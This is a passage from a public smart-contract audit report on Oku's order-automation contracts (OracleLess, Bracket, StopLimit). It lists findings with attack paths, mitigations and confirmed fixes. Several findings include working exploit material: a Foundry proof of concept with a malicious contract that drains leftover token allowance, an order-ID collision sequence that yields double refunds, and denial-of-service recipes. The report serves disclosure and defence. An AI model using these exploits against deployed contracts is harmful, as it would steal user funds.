https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L240

```solidity
    function execute(
        address target,
        bytes calldata txData,
        Order memory order
    ) internal returns (uint256 amountOut, uint256 tokenInRefund) {
        //update accounting
        uint256 initialTokenIn = order.tokenIn.balanceOf(address(this));
        uint256 initialTokenOut = order.tokenOut.balanceOf(address(this));

        //approve
 @->       order.tokenIn.safeApprove(target, order.amountIn);

        //perform the call
        (bool success, bytes memory reason) = target.call(txData);

        if (!success) {
            revert TransactionFailed(reason);
        }

        uint256 finalTokenIn = order.tokenIn.balanceOf(address(this));
        require(finalTokenIn >= initialTokenIn - order.amountIn, "over spend");
        uint256 finalTokenOut = order.tokenOut.balanceOf(address(this));

        require(
            finalTokenOut - initialTokenOut > order.minAmountOut,
            "Too Little Received"
        );

        amountOut = finalTokenOut - initialTokenOut;
        tokenInRefund = order.amountIn - (initialTokenIn - finalTokenIn);
    }
```

### Internal pre-conditions

There are pending orders in the contract, for example worth 100 ETH;,

### External pre-conditions

_No response_

### Attack Path

1. Attacker creates a malicious contract like the one on my POC
2. Attacker creates an order with 1 ETH, but the min amount out will be 1 wei
3. Attacker Fills their order immediately with the malicious contract.
4. By doing this the attack has earn approximately 1 ETH, they can do this multiple times to steal everything.

### Impact

1. The whole contract balance will be lost to the attacker.
2. Similar issue is on the Bracket Contract

### PoC

The output of the POC below shows that the attacker almost doubled their initial balance by performing this action.

```bash
[PASS] testAttack() (gas: 435837)
Logs:
  ATTACKER BALANCE BEFORE ATTACK :  100000000000000000000
  MALICIOUS CONTRACT ALLOWANCE   :  99999999999999999999
  ATTACK BALANCE AFTER ATTACK    :  199999999999999999998
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import {ERC20Mock} from "openzeppelin-contracts/contracts/mocks/token/ERC20Mock.sol";
import { AutomationMaster } from "../contracts/automatedTrigger/AutomationMaster.sol";
import { OracleLess } from "../contracts/automatedTrigger/OracleLess.sol";
import "../contracts/interfaces/uniswapV3/IPermit2.sol";
import "../contracts/interfaces/openzeppelin/ERC20.sol";
import "../contracts/interfaces/openzeppelin/IERC20.sol";

contract MaliciousTarget {

    IERC20 tokenIn;
    IERC20 tokenOut;

    constructor (IERC20 _tokenIn, IERC20 _tokenOut) {
        tokenIn = _tokenIn;
        tokenOut = _tokenOut;
        
    }

    fallback () external payable {
        tokenIn.transferFrom(msg.sender, address(this), 1);
        tokenOut.transfer(msg.sender, 1);
    }

    function spendAllowance(address victim) external {
        tokenIn.transferFrom(victim, msg.sender, 100 ether - 1);
    }


}


contract PocTest2 is Test {

    AutomationMaster automationMaster;
    OracleLess oracleLess;
    IPermit2 permit2;
    IERC20 tokenIn;
    IERC20 tokenOut;
    MaliciousTarget target;

    address attacker = makeAddr("attacker");
    address alice = makeAddr("alice");

    function setUp() public {
    
        automationMaster = new AutomationMaster();
        oracleLess = new OracleLess(automationMaster, permit2);
        tokenIn = IERC20(address(new ERC20Mock()));
        tokenOut = IERC20(address(new ERC20Mock()));

        target = new MaliciousTarget(tokenIn, tokenOut);
        //MINT
        ERC20Mock(address(tokenIn)).mint(alice, 100 ether);
        ERC20Mock(address(tokenIn)).mint(attacker, 100 ether);
        ERC20Mock(address(tokenOut)).mint(address(target), 1);

    }

    function testAttack() public {
        uint96 orderId;
        //Innocent User
        vm.startPrank(alice);
        tokenIn.approve(address(oracleLess), 100 ether);
        orderId = oracleLess.createOrder(tokenIn, tokenIn, 100 ether, 9 ether, alice, 1, false, '0x0');
        vm.stopPrank();

        //Attacker

        console.log("ATTACKER BALANCE BEFORE ATTACK : ", tokenIn.balanceOf(attacker));
        vm.startPrank(attacker);
        tokenIn.approve(address(oracleLess), 100 ether);
        orderId = oracleLess.createOrder(tokenIn, tokenOut, 100 ether, 0, attacker, 1, false, '0x0');

        oracleLess.fillOrder(1, orderId, address(target), "0x");

        console.log("MALICIOUS CONTRACT ALLOWANCE   : ",tokenIn.allowance(address(oracleLess), address(target)));

        //Spend allowance

        target.spendAllowance(address(oracleLess));

        console.log("ATTACK BALANCE AFTER ATTACK    : ", tokenIn.balanceOf(attacker));

        vm.stopPrank();

    }



}
```

### Mitigation

```diff
    function execute(
        address target,
        bytes calldata txData,
        Order memory order
    ) internal returns (uint256 amountOut, uint256 tokenInRefund) {
        //update accounting
        uint256 initialTokenIn = order.tokenIn.balanceOf(address(this));
        uint256 initialTokenOut = order.tokenOut.balanceOf(address(this));

        //approve
        order.tokenIn.safeApprove(target, order.amountIn);

        //perform the call
        (bool success, bytes memory reason) = target.call(txData);

        if (!success) {
            revert TransactionFailed(reason);
        }

+      order.tokenIn.safeApprove(target, 0);

        uint256 finalTokenIn = order.tokenIn.balanceOf(address(this));
        require(finalTokenIn >= initialTokenIn - order.amountIn, "over spend");
        uint256 finalTokenOut = order.tokenOut.balanceOf(address(this));

        require(
            finalTokenOut - initialTokenOut > order.minAmountOut,
            "Too Little Received"
        );

        amountOut = finalTokenOut - initialTokenOut;
        tokenInRefund = order.amountIn - (initialTokenIn - finalTokenIn);
    }
```

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue H-7: stopLimit Id collision with bracket orders due to no validation, opening up an attack to steal funds 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/761 

## Found by 
056Security, 0rpse, 0x007, 0x0x0xw3, 0x37, 0x486776, 0xAadi, 0xNirix, 0xRiO, 0xaxaxa, 0xc0ffEE, 0xeix, 0xhuh2005, 0xmurki, 0xumarkhatab, 62616279727564696e, Afriaudit, Atharv, Bigsam, Boy2000, Breaker, BugPull, Cayde-6, ChinmayF, Contest-Squad, DenTonylifer, ElKu, ExtraCaterpillar, Falendar, IvanFitro, JinxSalamV2, John44, JohnTPark24, Kenn.eth, KungFuPanda, Kyosi, LonWof-Demon, LordAdhaar, Matin, NickAuditor2, NoOneWinner, NoWinner, PNS, PeterSR, PoeAudits, Praise03, Ragnarok, Tri-pathi, TxGuard, Weed0607, Xcrypt, Z3R0, ami, aslanbek, auditism, bughuntoor, chista0x, covey0x07, durov, elvin.a.block, future2\_22, hals, iamandreiski, itcruiser00, joshuajee, krot-0025, lanrebayode77, lukris02, mladenov, mxteem, newspacexyz, nfmelendez, nikhil840096, onthehunt, oualidpro, phoenixv110, rudhra1749, safdie, silver\_eth, t.aksoy, t0x1c, tedox, tmotfl, tobi0x18, tomadimitrie, vinica\_boy, whitehair0330, xiaoming90, xseven, yovchev\_yoan, zhenyazhd, zhigang, zhoo, zxriptor

### Summary

High-severity vulnerability in Oku's dual-contract architecture where parallel order creation between `StopLimit.sol` and `Bracket.sol` enables order data corruption and potential double-refund exploitation through orderId collisions.

### Root Cause

```solidity
// Current implementation
function generateOrderId(address user) external returns (uint96) {
    return uint96(uint256(keccak256(abi.encodePacked(
        block.number,
        user
    ))));
}
```


Deterministic orderId generation lacks contract-specific entropy, allowing cross-contract collisions within the same block.

### Internal pre-conditions

1. Shared AutomationMaster instance between contracts
2. Mutable orders mapping in Bracket contract
3. Independent order creation flows

```solidity
mapping(uint96 => Order) public orders;
```

### External pre-conditions

1. MEV capabilities (same-block execution)
2. Sufficient token balance for multiple orders
3. Active protocol state

### Attack Path

```solidity
// Block N
// Step 1: Create Bracket order (5000 USDT)
bracket.createOrder({
    amountIn: 5000e6,
    recipient: attacker
});
// OrderId = hash(blockN + attacker)

// Same Block N
// Step 2: Create StopLimit order (10000 USDT)
stopLimit.createOrder({
    amountIn: 10000e6,
    recipient: attacker
});
// Internally calls bracket.fillStopLimitOrder
// Same OrderId = hash(blockN + attacker)

// Step 3: Cancel order twice
bracket.cancelOrder(orderId); // Refunds 10000 USDT
bracket.cancelOrder(orderId); // Refunds 10000 USDT again
```

### Impact

- Double-spend vulnerability
- Order state corruption
- Accounting system compromise
- Direct financial loss

### Mitigation

```solidity
contract AutomationMaster {
    // Add contract-specific entropy
    function generateOrderId(
        address user,
        address contractSource
    ) external returns (uint96) {
        return uint96(uint256(keccak256(abi.encodePacked(
            block.number,
            user,
            contractSource,
            _orderNonce++ // Additional entropy
        ))));
    }
    
    uint256 private _orderNonce;
}

// Update in Bracket.sol
function createOrder(...) external {
    uint96 orderId = MASTER.generateOrderId(msg.sender, address(this));
    // Rest of the function
}

// Update in StopLimit.sol
function createOrder(...) external {
    uint96 orderId = MASTER.generateOrderId(msg.sender, address(this));
    // Rest of the function
}
```

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue H-8: Insecure calls to `safeTransferFrom` leads to users tokens steal by attacker 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/789 

## Found by 
0x37, 0xaxaxa, 0xc0ffEE, Bigsam, Boy2000, BugPull, ChinmayF, John44, KungFuPanda, Laksmana, LonWof-Demon, PoeAudits, Ragnarok, Tri-pathi, Xcrypt, Z3R0, bughuntoor, c-n-o-t-e, covey0x07, future2\_22, gajiknownnothing, hals, iamandreiski, joshuajee, lanrebayode77, nikhil840096, phoenixv110, rahim7x, silver\_eth, t.aksoy, tobi0x18, vinica\_boy, whitehair0330, xiaoming90, y51r, zhoo, zxriptor

### Summary

The function `safeTransferFrom()` is used to transfer tokens from user to the protocol contract. This function is used in `modifyOrder` and `createOrder` with the recipent address as the `owner` form who the tokens will be transfered from. An attacker can abuse this functionnality to create unfaire orders for a protocol user that approve more tokens than needed to the protocol contract the fill the order immediatly and gain instant profit while the victim lost his tokens.

### Root Cause

In `OracleLess.sol::procureTokens():280`
https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L280
`procureTokens()` implement tokens transfer from an owner address to the protocol contract

In `StopLimit.sol::createOrder():171`
https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/StopLimit.sol#L171

In `StopLimit.sol::modifyOrder():226-230`
https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/StopLimit.sol#L226-L230

In `Bracket.sol::modifyOrder():250-254`
https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L250-L254

### Internal pre-conditions

_No response_

### External pre-conditions

1. A user should have approve more tokens than needed for a trade that whould result in some residual allowance to the protocole contract

### Attack Path

1. The attacker create/modify an unfaire order with the victim as recipent with an amounIn <= residual allowance
2. The prococol then transfer the tokens from the user to create the order
3. The attacker fill the order an gain instant profit

### Impact

_No response_

### PoC

_No response_

### Mitigation

It would be better to use `msg.sender` to ensure that the `recipient/owner` of the order is the order creator or juste use `msg.sender` as parameter to the `safeTransferFrom()` function call instead of order recipient

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-1: Bracket and StopLimit contracts are vulnerable to DoS attacks. 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/72 

## Found by 
Contest-Squad, vinica\_boy

### Summary

Users can create uncancellable order and brick the `Bracket` and `StopLimit` contracts. Both contracts have an upper limit for their pending orders defined in `AutomationMaster` contract. This will ensure that length of the `pendingOrderIds` array wont grow indefinitely and it can be traversed with the current gas block limit. Also, the admin can cancel orders if users create inexecutable order which only take space in the array.

But there is case where orders wont be possible to be cancelled by admin when the tokenIn is USDT which will allow users to fulfill the supported amount of orders with order that will never be in range to be executed. For example bracket order for WETH with stopPrice = 0 and takeProfit = 100000 USD
### Root Cause
In `_cancelOrder()` the `tokenIn` amount is send back to the recipient:
`order.tokenIn.safeTransfer(order.recipient, order.amountIn)`

But this call will always revert for `order.recipient` = `address(0)`. Here is the `_transfer()` function of USDT:
```solidity
function _transfer(address sender, address recipient, uint256 amount) internal virtual {
        require(sender != address(0), "ERC20: transfer from the zero address");
@>      require(recipient != address(0), "ERC20: transfer to the zero address");

        _beforeTokenTransfer(sender, recipient, amount);

        _balances[sender] = _balances[sender].sub(amount, "ERC20: transfer amount exceeds balance");
        _balances[recipient] = _balances[recipient].add(amount);
        emit Transfer(sender, recipient, amount);
    }
```

And when order is created, `recipient` can be set to `address(0)` since there are no constraints.

`_cancelOrder()`: https://github.com/sherlock-audit/2024-11-oku/blob/ee3f781a73d65e33fb452c9a44eb1337c5cfdbd6/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L501C1-L520C6

### Internal pre-conditions

N/A
### External pre-conditions

N/A
### Attack Path

User create enough orders with recipient set to `address(0)` to make the length of `pendingOrderIds` reach `AutomationMaster.maxPendingOrders`.
We assume that this does not lead to DoS and array elements can be traversed within the block gas limit.
Admin cannot cancel such orders and can only increase the `maxPendingOrders`.
This process can happen again and again until the size of `pendingOrderIds` and `maxPendingOrders` reach numbers for which gas cost to traverse the whole array would be more than the current gas block limit.

### Impact

Complete DoS for `Bracket` and `StopLimit` contracts.

### PoC

N/A
### Mitigation

Ensure order recipient to be different than `address(0)`.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-2: Incorrect Freshness Logic Validation in PythOracle breaking the entire mechanism for triggering orders 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/115 

## Found by 
0x486776, 0xCNX, 0xMitev, 0xNirix, 0xRiO, 0xShoonya, 0xaxaxa, 0xc0ffEE, 0xgremlincat, 0xmujahid002, 10ap17, 4gontuk, BijanF, Boy2000, BugPull, ChaosSR, Contest-Squad, DharkArtz, ExtraCaterpillar, Icon0x, John44, LonWof-Demon, LordAdhaar, MoonShadow, NickAuditor2, PoeAudits, Pro\_King, Smacaud, Sparrow\_Jac, TxGuard, Uddercover, Waydou, Weed0607, X0sauce, Xcrypt, ZanyBonzy, curly, durov, jovemjeune, lukris02, mladenov, mxteem, nikhilx0111, oxwhite, pkabhi01, s0x0mtee, safdie, sakibcy, silver\_eth, skid0016, t0x1c, tmotfl, tnevler, udo, vinica\_boy, xiaoming90, yovchev\_yoan, zhenyazhd, zhoo

### Summary

The **PythOracle** contract incorrectly validates the freshness of price data using the **getPriceUnsafe()** function. The current logic ensures that prices are always considered stale, which results in valid orders failing to execute.



### Root Cause

**In PythOracle.sol:29, the logic :**
https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/oracle/External/PythOracle.sol#L28-L31

is incorrect. The condition ensures that the price is always considered stale, regardless of whether the price is recent or valid. The comparison fails to verify if the price.publishTime is newer than the defined threshold.



### Internal pre-conditions

1- The **noOlderThan** parameter is set during the function call, defining the allowed freshness window for price data.
2- A valid **price.publishTime** is provided by the oracle, but due to incorrect logic, it fails validation.

### External pre-conditions

1- The price feed from the Pyth Oracle contains a valid and fresh publishTime that is newer than block.timestamp - noOlderThan.
2- No tampering or delays in oracle updates occur externally.


### Attack Path

1- Alice places a stop-limit order for a token pair using the **PythOracle** as the price feed.
2- The oracle updates its price feed, providing a fresh price with a **publishTime** newer than **block.timestamp - noOlderThan.**
3- When **checkInRange()** is called, the require condition in PythOracle.sol:29 evaluates the price as stale, despite it being valid.
4- The order fails to execute as the system misinterprets the freshness of the price data.

### Impact

**The protocol and its users face the following consequences:**

**User Losses:**
- Orders fail to execute at the right price, leading to missed opportunities for profit or failure to exit losing positions.
- This affects users placing stop-loss or take-profit orders reliant on timely price updates.

**Protocol Reputation:**
- Continuous failures in executing valid orders due to perceived stale data undermine user trust in the system.

### PoC

### Example Scenario
1- Alice places a stop-limit order to sell Token A for Token B if the price of Token A falls below 50.
2- The oracle updates its price feed with a publishTime of block.timestamp - 5 seconds.
3- The noOlderThan parameter is set to 30 seconds.

**Execution:**
**The condition in PythOracle.sol:29 evaluates:**
```solidity

require(price.publishTime < block.timestamp - 30, "Stale Price");
```
 - **With price.publishTime = block.timestamp - 5, the condition becomes:**
```solidity

block.timestamp - 5 < block.timestamp - 30
```
 - This condition is always false, causing the price to be deemed stale.
 
**Result:**
 - Alice's stop-limit order does not execute, resulting in financial losses as she misses the opportunity to sell her tokens before the price drops further.

### Mitigation

Correct the logic to ensure the freshness validation verifies that the **publishTime is newer than the threshold:**

```solidity

require(price.publishTime >= block.timestamp - noOlderThan, "Stale Price");
```

**The following test demonstrates the issue and verifies the fix:**

```solidity

// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

contract PythOracleTest is Test {
    uint256 public noOlderThan = 30;

    function testIncorrectFreshnessCheck() public {
        uint256 currentTime = block.timestamp;
        uint256 validPublishTime = currentTime - 5;

        // Incorrect logic
        bool stale = (validPublishTime < currentTime - noOlderThan);
        assertTrue(stale); // This fails even though the price is valid.

        // Correct logic
        bool fresh = (validPublishTime >= currentTime - noOlderThan);
        assertTrue(fresh); // This passes as the price is valid.
    }
}
```

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-3: Order will be executed with wrong slippage if by the time of execution, price crosses take profit 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/146 

## Found by 
LonWof-Demon, ami, bughuntoor, covey0x07

### Summary
An order's direction is determined by whether the current `exchangeRate` is below or above the `takeProfit` price 

```solidity
        orders[existingOrderId] = Order({
            orderId: existingOrderId,
            takeProfit: takeProfit,
            stopPrice: stopPrice,
            amountIn: amountIn,
            tokenIn: tokenIn,
            tokenOut: tokenOut,
            recipient: recipient,
            takeProfitSlippage: takeProfitSlippage,
            feeBips: feeBips,
            stopSlippage: stopSlippage,
            direction: MASTER.getExchangeRate(tokenIn, tokenOut) > takeProfit //exchangeRate in/out > takeProfit
        });
```

However, this could be problematic, in the case where by the time the user's transaction is executed, the price moves beyond the `takeProfit` price and changes direction.

```solidity
    function checkInRange(
        Order memory order
    )
        internal
        view
        returns (bool inRange, bool takeProfit, uint256 exchangeRate)
    {
        exchangeRate = MASTER.getExchangeRate(order.tokenIn, order.tokenOut);
        if (order.direction) {
            //check for take profit price
            if (exchangeRate <= order.takeProfit) {
                return (true, true, exchangeRate);
            }
            //check for stop price
            if (exchangeRate >= order.stopPrice) {
                return (true, false, exchangeRate);
            }
        } else {
            //check for take profit price
            if (exchangeRate >= order.takeProfit) {
                return (true, true, exchangeRate);
            }
            //check for stop price
            if (exchangeRate <= order.stopPrice) {
                return (true, false, exchangeRate);
            }
        }
    }
```


In this case both of the `takeProfit` and `stopPrice` would be on the same side of the price, which would also make it instantly executable. The only problem is that it would be treated as a stop, rather than a `takeProfit`, which would result in using the `stopSlippage` , instead of the `takeProfitSlippage`. 

In the case where the `stopSlippage` is higher than the `takeProfit` slippage, this would expose the user to a higher loss of funds than expected.

### Root Cause

Wrong direction logic.

### Attack Path
1. Current WETH/ USDC price is $3000
2. User creates an offer with tp $3100 and `stopPrice` $2800. `takeProfitSlippage` is 5% and `stopPriceSlippage` is 15%
3. By the time the user's tx is executed, WETH's price goes above $3100. This changes the order's direction.
4. Both of the tp price and stop price are below the current price.
5. The order will be executed as a stop price, using the 15% slippage. This exposes the user to extra 10% loss.

### Impact
Using wrong slippage parameter.

### Affected Code
https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L492

### Mitigation
Allow the user to specify the direction.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-4: User can brick the `Bracket` contract by inputing malicious `txData` 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/202 

## Found by 
0xaxaxa, 0xloscar01, 0xpetern, 10ap17, AshishLac, ChinmayF, ExtraCaterpillar, KiroBrejka, Laksmana, Sparrow\_Jac, ZanyBonzy, auditism, jah, phoenixv110, t.aksoy, t0x1c, whitehair0330, wickie, y51r

### Summary

User can brick the `Bracket` contract by inputing malicious `txData`. This is possible because in all of the swap related contracts (`OracleLess`, `Bracket`), the `txData` is provided from the caller one way or another. This will brick the swapping functionality of any token practically locking the funds of every user in the contract. Part of this happens due to the behaviour of [`safeApprove`](https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/interfaces/openzeppelin/SafeERC20.sol#L45-L54) function, which looks like this:
```solidity
   function safeApprove(IERC20 token, address spender, uint256 value) internal {
        // safeApprove should only be called when setting an initial allowance,
        // or when resetting it to zero. To increase and decrease it, use
        // 'safeIncreaseAllowance' and 'safeDecreaseAllowance'
        require(
            (value == 0) || (token.allowance(address(this), spender) == 0),
            "SafeERC20: approve from non-zero to non-zero allowance"
        );
        _callOptionalReturn(token, abi.encodeWithSelector(token.approve.selector, spender, value));
    }

```
As seen in the block of code, the function requires the value of approval to be 0 or the existing allowance to be 0 in order for the tx to go through.

### Root Cause

the behaviour of `safeApprove` function, which is due to the old OpenZeppelin version used in the system

### Internal pre-conditions

User performing an upkeep with malicious `txData` that will leave 1 wei of a corresponding worth of allowance, which will be enough for the `execute` function to revert at the following line:
```solidity
    function execute(
        address target,
        bytes memory txData,
        uint256 amountIn,
        IERC20 tokenIn,
        IERC20 tokenOut,
        uint16 bips
    ) internal returns (uint256 swapAmountOut, uint256 tokenInRefund) {
        //update accounting
        uint256 initialTokenIn = tokenIn.balanceOf(address(this));
        uint256 initialTokenOut = tokenOut.balanceOf(address(this));

        //approve
@>        tokenIn.safeApprove(target, amountIn);
```

### External pre-conditions

None

### Attack Path

1. User creates an order
2. The order is ready to be fulfilled (Ready for the `performUpkeep` function to be called)
3. As seen in the following block of code, the caller of `performUpkeep` function is allowed to specify his perform data input, meaning he is absolutely free to compute the malicious `txData`, which will have `amountIn - 1` as the amount that the `target` address needs to swap:
```solidity
 function performUpkeep(
@>        bytes calldata performData
    ) external override nonReentrant {
```
4. The `execute` function is called, and the following block of code is executed:
```solidity
    function execute(
        address target,
        bytes memory txData,
        uint256 amountIn,
        IERC20 tokenIn,
        IERC20 tokenOut,
        uint16 bips
    ) internal returns (uint256 swapAmountOut, uint256 tokenInRefund) {
        //update accounting
        uint256 initialTokenIn = tokenIn.balanceOf(address(this));
        uint256 initialTokenOut = tokenOut.balanceOf(address(this));

        //approve
        tokenIn.safeApprove(target, amountIn);

        //perform the call
        (bool success, bytes memory result) = target.call(txData);
```
We approve the `target` address with `amountIn`, which is the `amountIn` saved in the `orders` mapping.
5. Then, after the swap is performed, the target address would have used `amountIn - 1` tokens to perform the swap, leaving it with 1 wei worth of the corresponding token of allowance, which due to the `safeApprove` behaviour will revert the function every time someone tries to swap with the same `tokenIn` as the attacker swapped.

### Impact

User can block the usage of every single existing `ERC20` including those the system wants to comply with

### PoC

_No response_

### Mitigation

The OpenZeppelin version is outdated. Upgrade the version to the newest one possible and use `forceApprove` instead of `safeApprove`

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-5: In OracleLess.createOrder() feeBips value validation is missing 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/277 

## Found by 
phoenixv110

### Summary

The max value of `feeBips` should be ***<=10000***. But this validation is missing in `createOrder()`. All such orders where feeBips is > 10000 will revert in `execute()` method. A malicious user can create 100s of such orders which never execute even if the price conditions are met. It can use `USDC` as tokenIn and blacklist itself so that `_cancelOrder()` also reverts. As `_cancelOrder()` tries to transfer tokenIn to the user. If the receiver is blacklisted user then transfer will fail. This was the malicious user can create 1 wei orders will can neither execute nor cancellable. 

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L38C5-L67C6

### Root Cause

Missing feeBips input validation in `createOrder()`

### Internal pre-conditions

_No response_

### External pre-conditions

_No response_

### Attack Path

_No response_

### Impact

Such orders will exist in the `pendingOrderIds` which can not be deleted from the queue. These orders can increase the queue size until the max gas usage limit is reached. Which will DoS all other orders.

### PoC

_No response_

### Mitigation

Add the check `feeBips <= 10000` in `createOrder()` of `OracelLess.sol`.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-6: A malicious attacker can create many orders that is not cancelable. 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/331 

## Found by 
covey0x07, vinica\_boy

### Summary
When a user creates an order in the `OracleLess` contract, he can add a malicous token contract that reverts when tokens are transferred from the `OracleLess` contract. This order can't be canceled by admin. A malicious attacker can create this kind of order as many as he can to grife the protocol.

### Root Cause
At [OracleLess.sol#L38](https://github.com/sherlock-audit/2024-11-oku/blob/ee3f781a73d65e33fb452c9a44eb1337c5cfdbd6/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L38), there is no restrictions for `tokenIn`.
Any contract that implements `IERC20` can be `tokenIn`.

### Internal pre-conditions
N/A

### External pre-conditions
N/A

### Attack Path
- Alice creates a malicous token contract that reverts if token is transferred from the `OracleLess` contract.
- Alice creates orders by using this fake token contract.
- This order can't be cancelable as it reverts at [L160](https://github.com/sherlock-audit/2024-11-oku/blob/ee3f781a73d65e33fb452c9a44eb1337c5cfdbd6/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L160).
```solidity
    function _cancelOrder(Order memory order) internal returns (bool) { 
        //refund tokenIn amountIn to recipient
 @>     order.tokenIn.safeTransfer(order.recipient, order.amountIn);
```

### Impact
- A malicous attacker can grief the protocol by making a lot of uncancelable orders.
- All users of the protocol wastes significant gas in whenever they fill or cancel orders.

### Mitigation
It is recommended to add mechanism to whitelist tokens.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-7: Malicious User can Poison Bracket.sol with Blacklisted Accounts 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/424 

## Found by 
Boy2000, PoeAudits, iamandreiski

### Summary

The missing check for blacklisted accounts when creating orders allows users to specify a blacklisted account as the recipient of an easily executable order to freeze execution of the orderbook. This will also prevent the order from being canceled by the admin, since the cancelOrder function attempts to send tokens to the order.recipient, which is blacklisted. This can be used to fill up the arrays which contain pendingOrders, which will eventually DOS the protocol when the maxPendingOrders is reached. 

### Root Cause

The protocol expects to use tokens with blacklists, and allows users to specify the recipient address where tokens will be sent without properly validation if transferring tokens is possible to the recipient address. 

Bracket.sol:procureTokens uniquely uses msg.sender to take the tokens from:

https://github.com/sherlock-audit/2024-11-oku/blob/ee3f781a73d65e33fb452c9a44eb1337c5cfdbd6/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L362C1-L368C15

This allows a non-blacklisted address to create and pay for an order for a blacklisted account. This then becomes uncancelable due to the Bracket.sol:_cancelOrder function attempting to return these tokens to the order.recipient:

https://github.com/sherlock-audit/2024-11-oku/blob/ee3f781a73d65e33fb452c9a44eb1337c5cfdbd6/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L510C1-L511C77

### Internal pre-conditions

1. A token with a blacklist is added to the protocol. 

### External pre-conditions

1. The token must have a blacklist.

### Attack Path

1. The attacker calls createOrder in Bracket.sol with the recipient field set to a blacklisted address for a token pair added to the protocol as cheaply as possible.
2. The attacker repeats this until the pendingOrderIds array is full of uncancelable orders.


### Impact

This will cause a DOS to the protocol when the pendingOrderIds reaches maxPendingOrders:

https://github.com/sherlock-audit/2024-11-oku/blob/ee3f781a73d65e33fb452c9a44eb1337c5cfdbd6/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L462C1-L465C11

This will also cause the ArrayMutation:removeFromArray to explode in gas costs.

### PoC

```solidity
//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import {Test, console2 as console} from "lib/forge-std/src/Test.sol";
import {Gas} from "test/Gas.sol";
import "src/automatedTrigger/IAutomation.sol";
import {OracleLess} from "src/automatedTrigger/OracleLess.sol";
import {AutomationMaster} from "src/automatedTrigger/AutomationMaster.sol";
import {Bracket} from "src/automatedTrigger/Bracket.sol";
import {StopLimit} from "src/automatedTrigger/StopLimit.sol";
import {IPermit2} from "src/interfaces/uniswapV3/IPermit2.sol";
import {IERC20} from "src/interfaces/openzeppelin/IERC20.sol";

contract Setup is Test, Gas {
    AutomationMaster internal automation;
    OracleLess internal oracleLess;
    Bracket internal bracket;
    StopLimit internal stopLimit;

    IPermit2 internal permit;

    IERC20 internal weth = IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    IERC20 internal usdc = IERC20(0xaf88d065e77c8cC2239327C5EDb3A432268e5831);

    address internal _alice = address(0x1111);
    address internal _bob = address(0x2222);

    address internal _admin = address(0x12345);

    address internal _wethWhale = 0xC6962004f452bE9203591991D15f6b388e09E8D0;
    address internal _usdcWhale = 0x70d95587d40A2caf56bd97485aB3Eec10Bee6336;

    function setUp() public virtual {
        uint256 forkId = vm.createSelectFork("http:127.0.0.1:8545");

        vm.startPrank(_admin);
        automation = new AutomationMaster();
        permit = IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);

        bracket = new Bracket(IAutomationMaster(address(automation)), permit);
        stopLimit = new StopLimit(
            IAutomationMaster(address(automation)),
            IBracket(address(bracket)),
            permit
        );
        oracleLess = new OracleLess(automation, permit);

        vm.stopPrank();
        vm.startPrank(_wethWhale);
        weth.transfer(_alice, 10 ether);
        weth.transfer(_bob, 10 ether);
        vm.stopPrank();

        vm.startPrank(_usdcWhale);
        usdc.transfer(_alice, 10000e6);
        usdc.transfer(_bob, 10000e6);
        vm.stopPrank();

        IERC20[] memory tokens = new IERC20[](2);
        tokens[0] = weth;
        tokens[1] = usdc;
        IPythRelay[] memory relays = new IPythRelay[](2);
